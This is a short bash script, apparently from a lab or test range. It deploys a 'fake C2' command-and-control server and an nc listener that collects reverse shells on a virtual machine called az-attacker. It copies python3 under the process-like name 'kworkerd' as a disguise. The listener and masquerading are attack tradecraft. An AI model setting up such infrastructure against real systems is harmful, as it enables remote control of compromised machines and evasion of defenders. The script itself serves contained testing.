#!/usr/bin/env bash
# Deploys/starts the fake C2 (port 8080) and a listener on 4444 on az-attacker (ext-host). Idempotent.
set -euo pipefail; cd "$(dirname "$0")"
export COPYFILE_DISABLE=1
tar -C payloads -czf /tmp/.c2.tgz c2server.py www && multipass transfer /tmp/.c2.tgz az-attacker:/tmp/c2.tgz
multipass exec az-attacker -- sudo bash -c '
mkdir -p /opt/c2/tasks && tar -C /opt/c2 -xzf /tmp/c2.tgz 2>/dev/null; cp -L /usr/bin/python3 /opt/c2/www/kworkerd
systemctl is-active -q az-c2 || systemd-run -q --unit=az-c2 --working-directory=/opt/c2 -p StandardOutput=append:/opt/c2/c2.log -p StandardError=append:/opt/c2/c2.log /usr/bin/python3 -u /opt/c2/c2server.py 8080
systemctl is-active -q az-listener || systemd-run -q --unit=az-listener /bin/bash -c "while true; do timeout 60 nc -lnp 4444 </dev/null >>/opt/c2/shells.log 2>&1; done"
sleep 2; ss -ltn | grep -E ":(8080|4444)" || true'
